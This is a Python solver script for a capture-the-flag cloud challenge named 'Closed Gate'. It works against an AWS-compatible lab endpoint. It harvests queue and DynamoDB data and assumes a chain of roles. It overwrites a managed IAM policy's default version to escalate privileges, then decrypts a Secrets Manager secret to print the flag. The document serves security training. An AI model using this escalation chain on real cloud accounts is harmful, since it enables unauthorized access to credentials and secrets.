#!/usr/bin/env python3
"""
Closed Gate - end to end solver (Python port of solve_closed_gate.sh)

Usage:
    python3 solve_closed_gate.py --aws IP:PORT --browser IP:PORT

Requires:
    pip install boto3 requests
"""

import argparse
import base64
import json
import sys
import tempfile
from pathlib import Path

import requests
import boto3
from botocore.config import Config
from botocore.exceptions import ClientError, BotoCoreError


def die(msg, code=1):
    print(msg)
    sys.exit(code)


def pretty(obj):
    print(json.dumps(obj, indent=2, default=str))


def make_client(service, endpoint_url, access_key, secret_key, session_token=None, region="us-east-1"):
    return boto3.client(
        service,
        endpoint_url=endpoint_url,
        aws_access_key_id=access_key,
        aws_secret_access_key=secret_key,
        aws_session_token=session_token,
        region_name=region,
        config=Config(retries={"max_attempts": 3}),
    )


def main():
    parser = argparse.ArgumentParser(description="Closed Gate end-to-end solver")
    parser.add_argument("--aws", dest="aws_hostport", required=True, help="IP:PORT of the AWS-compatible endpoint")
    parser.add_argument("--browser", dest="browser_hostport", required=True, help="IP:PORT of the browser/creds endpoint")
    args = parser.parse_args()

    aws_endpoint = f"http://{args.aws_hostport}"
    region = "us-east-1"

    # ---- Step 0: fetch initial creds from the browser endpoint ----
    creds_url = f"http://{args.browser_hostport}/player-creds.json"
    print(f"[*] Fetching creds from {creds_url} ...")
    try:
        resp = requests.get(creds_url, timeout=10)
        resp.raise_for_status()
        creds_json = resp.json()
    except Exception as e:
        die(f"[!] Failed to fetch creds from browser endpoint. Check --browser IP:PORT.\n{e}")

    pretty(creds_json)

    base_ak = creds_json.get("access_key_id")
    base_sk = creds_json.get("secret_access_key")
    if not base_ak or not base_sk:
        die("[!] Creds JSON missing access_key_id / secret_access_key")

    workdir = Path(tempfile.mkdtemp())
    print(f"[*] Working dir: {workdir}")

    print("[*] Confirming identity...")
    sts = make_client("sts", aws_endpoint, base_ak, base_sk, region=region)
    try:
        identity = sts.get_caller_identity()
    except (ClientError, BotoCoreError) as e:
        die(f"Bad creds/endpoint\n{e}")
    pretty(identity)
    account_id = identity["Account"]

    maint_queue_url = f"{aws_endpoint}/{account_id}/registry-maintenance-queue"
    table_name = "registry-plate-index"

    sqs = make_client("sqs", aws_endpoint, base_ak, base_sk, region=region)
    dynamodb = make_client("dynamodb", aws_endpoint, base_ak, base_sk, region=region)

    # ---- Step 1: drain maintenance queue, dedupe bodies ----
    print("[*] Draining maintenance queue (multiple short polls)...")
    bodies = []
    for _ in range(15):
        try:
            resp = sqs.receive_message(
                QueueUrl=maint_queue_url,
                MaxNumberOfMessages=10,
                VisibilityTimeout=2,
                WaitTimeSeconds=1,
            )
        except (ClientError, BotoCoreError):
            continue
        for m in resp.get("Messages", []):
            bodies.append(m.get("Body"))

    unique_bodies = sorted(set(b for b in bodies if b))
    messages_path = workdir / "messages.txt"
    messages_path.write_text("\n".join(unique_bodies) + ("\n" if unique_bodies else ""))
    print(f"[*] Unique messages collected: {len(unique_bodies)}")
    for b in unique_bodies:
        print(b)

    # ---- Step 2: find the plate pair sharing the same job_external_id ----
    print("[*] Looking for duplicate job_external_id across different plate_ids...")
    parsed_msgs = []
    for b in unique_bodies:
        try:
            parsed_msgs.append(json.loads(b))
        except json.JSONDecodeError:
            continue

    job_counts = {}
    for m in parsed_msgs:
        job = m.get("job_external_id")
        if job is not None:
            job_counts[job] = job_counts.get(job, 0) + 1

    dup_job = None
    for job, count in sorted(job_counts.items(), key=lambda kv: -kv[1]):
        if count > 1:
            dup_job = job
            break

    if not dup_job:
        die(
            "[!] No duplicate job_external_id found automatically.\n"
            f"[!] Inspect {messages_path} manually, or rerun (queue draw is randomized)."
        )
    print(f"[*] Duplicate job_external_id found: {dup_job}")

    candidates = [m.get("plate_id") for m in parsed_msgs if m.get("job_external_id") == dup_job]
    print(f"[*] Candidate plates sharing that job: {' '.join(candidates)}")

    # ---- Step 3: query DynamoDB for each candidate, pick the ACTIVE one ----
    live_plate = None
    live_item = None
    for p in candidates:
        print(f"[*] Checking {p} in DynamoDB...")
        item = dynamodb.get_item(TableName=table_name, Key={"plate_id": {"S": p}})
        pretty(item)
        status = item.get("Item", {}).get("status", {}).get("S")
        if status == "ACTIVE":
            live_plate = p
            live_item = item

    if not live_plate:
        die("[!] No ACTIVE plate found among candidates. Widen the search (more polls) or check messages.txt manually.")

    print(f"[+] Live plate: {live_plate}")
    pretty(live_item)

    # ---- Step 4: extract fields from the live item ----
    def field(name):
        return live_item["Item"][name]["S"]

    custody_ext = field("custody_external_id")
    indexer_ext = field("indexer_external_id")
    verifier_ext = field("verifier_external_id")
    custodian_ext = field("custodian_external_id")
    custody_role = field("custody_role_arn")
    indexer_role = field("indexer_role_arn")
    verifier_role = field("verifier_role_arn")
    custodian_role = field("custodian_role_arn")
    bucket = field("artifacts_bucket")
    bundle_key = field("policy_bundle_key")
    bundle_kms = field("policy_kms_key_id")
    policy_arn = f"arn:aws:iam::{account_id}:policy/ShardReaderPolicy"

    print(f"[*] custody_role={custody_role}  external_id={custody_ext}")
    print(f"[*] indexer_role={indexer_role}  external_id={indexer_ext}")
    print(f"[*] verifier_role={verifier_role} external_id={verifier_ext}")
    print(f"[*] custodian_role={custodian_role} external_id={custodian_ext}")
    print(f"[*] bucket={bucket} key={bundle_key} kms={bundle_kms}")

    def assume(role_arn, session_name, ext_id, ak, sk, st=None):
        c = make_client("sts", aws_endpoint, ak, sk, st, region=region)
        try:
            result = c.assume_role(
                RoleArn=role_arn,
                RoleSessionName=session_name,
                ExternalId=ext_id,
            )
        except (ClientError, BotoCoreError) as e:
            return {"error": str(e)}
        return result

    def check_creds(result, label):
        if "Credentials" not in result:
            print(f"[!] Failed to assume role for: {label}")
            pretty(result)
            sys.exit(1)

    def creds_tuple(result):
        c = result["Credentials"]
        return c["AccessKeyId"], c["SecretAccessKey"], c["SessionToken"]

    # ---- Step 5: assume custody-reader, download encrypted bundle ----
    print("[*] Assuming custody-reader role...")
    creds1 = assume(custody_role, "maple", custody_ext, base_ak, base_sk)
    check_creds(creds1, "custody-reader (maple)")
    pretty(creds1)
    ak1, sk1, st1 = creds_tuple(creds1)

    print("[*] Downloading encrypted policy bundle...")
    s3 = make_client("s3", aws_endpoint, ak1, sk1, st1, region=region)
    bundle_path = workdir / "bundle.enc"
    with open(bundle_path, "wb") as f:
        obj = s3.get_object(Bucket=bucket, Key=bundle_key)
        f.write(obj["Body"].read())

    # ---- Step 6: decrypt bundle with KMS (still custody-reader creds) ----
    print("[*] Decrypting bundle...")
    kms1 = make_client("kms", aws_endpoint, ak1, sk1, st1, region=region)
    with open(bundle_path, "rb") as f:
        ciphertext = f.read()
    decrypt_out = kms1.decrypt(CiphertextBlob=ciphertext, KeyId=bundle_kms)
    plaintext_bytes = decrypt_out["Plaintext"]
    if isinstance(plaintext_bytes, str):
        plaintext_bytes = base64.b64decode(plaintext_bytes)
    bundle_plain_path = workdir / "bundle_plain.json"
    bundle_plain_path.write_bytes(plaintext_bytes)
    bundle_plain = json.loads(plaintext_bytes)
    print("[*] Decrypted bundle contents:")
    pretty(bundle_plain)

    session_policy = bundle_plain["policy_document"]
    session_policy_path = workdir / "session-policy.json"
    session_policy_path.write_text(json.dumps(session_policy))

    bundle_policy_arn = bundle_plain.get("managed_policy_arn")
    if bundle_policy_arn:
        policy_arn = bundle_policy_arn

    # ---- Step 7: assume indexer role (CHAINED off custody-reader creds), publish new policy version ----
    print("[*] Assuming indexer role (chained from custody-reader creds)...")
    creds2 = assume(indexer_role, "pebble", indexer_ext, ak1, sk1, st1)
    check_creds(creds2, "indexer (pebble)")
    ak2, sk2, st2 = creds_tuple(creds2)

    print(f"[*] Creating new default policy version on {policy_arn} ...")
    iam2 = make_client("iam", aws_endpoint, ak2, sk2, st2, region=region)
    iam2.create_policy_version(
        PolicyArn=policy_arn,
        PolicyDocument=json.dumps(session_policy),
        SetAsDefault=True,
    )

    # ---- Step 8: re-walk the full role chain with the now-updated policy ----
    print("[*] Re-assuming custody-reader (from base clerk creds)...")
    creds3 = assume(custody_role, "river", custody_ext, base_ak, base_sk)
    check_creds(creds3, "custody-reader (river)")
    ak3, sk3, st3 = creds_tuple(creds3)

    print("[*] Assuming indexer (chained from custody-reader)...")
    creds4 = assume(indexer_role, "pebble2", indexer_ext, ak3, sk3, st3)
    check_creds(creds4, "indexer (pebble2)")
    ak4, sk4, st4 = creds_tuple(creds4)

    print("[*] Assuming verifier-runner (chained from indexer)...")
    creds5 = assume(verifier_role, "lantern", verifier_ext, ak4, sk4, st4)
    check_creds(creds5, "verifier-runner (lantern)")
    ak5, sk5, st5 = creds_tuple(creds5)

    print("[*] Assuming shard-custodian (chained from verifier-runner)...")
    creds6 = assume(custodian_role, "clover", custodian_ext, ak5, sk5, st5)
    check_creds(creds6, "shard-custodian (clover)")
    ak6, sk6, st6 = creds_tuple(creds6)

    # ---- Step 9: read + decrypt the live shard secret ----
    plate_suffix = live_plate.lower()
    if plate_suffix.startswith("plate-"):
        plate_suffix = plate_suffix[len("plate-"):]
    secret_id = f"registry/shard/live-shard-{plate_suffix}"
    print(f"[*] Fetching secret: {secret_id}")

    secretsmanager = make_client("secretsmanager", aws_endpoint, ak6, sk6, st6, region=region)
    secret_val = secretsmanager.get_secret_value(SecretId=secret_id)
    secret_binary = secret_val.get("SecretBinary")
    if isinstance(secret_binary, str):
        secret_binary = base64.b64decode(secret_binary)
    live_secret_enc_path = workdir / "live-secret.enc"
    live_secret_enc_path.write_bytes(secret_binary)

    # find KMS key used to decrypt live shard, from the session policy's DecryptLiveShard statement
    final_kms = None
    for stmt in session_policy.get("Statement", []):
        if stmt.get("Sid") == "DecryptLiveShard":
            resource = stmt.get("Resource")
            if isinstance(resource, str) and "key/" in resource:
                final_kms = resource.split("key/", 1)[1]
            break

    print(f"[*] Decrypting final secret with KMS key {final_kms} ...")
    kms6 = make_client("kms", aws_endpoint, ak6, sk6, st6, region=region)
    final_decrypt = kms6.decrypt(CiphertextBlob=secret_binary, KeyId=final_kms)
    final_plain = final_decrypt["Plaintext"]
    if isinstance(final_plain, str):
        final_plain = base64.b64decode(final_plain)

    print()
    print("==============================")
    print("FLAG:")
    print(final_plain.decode(errors="replace"))
    print("==============================")


if __name__ == "__main__":
    main()
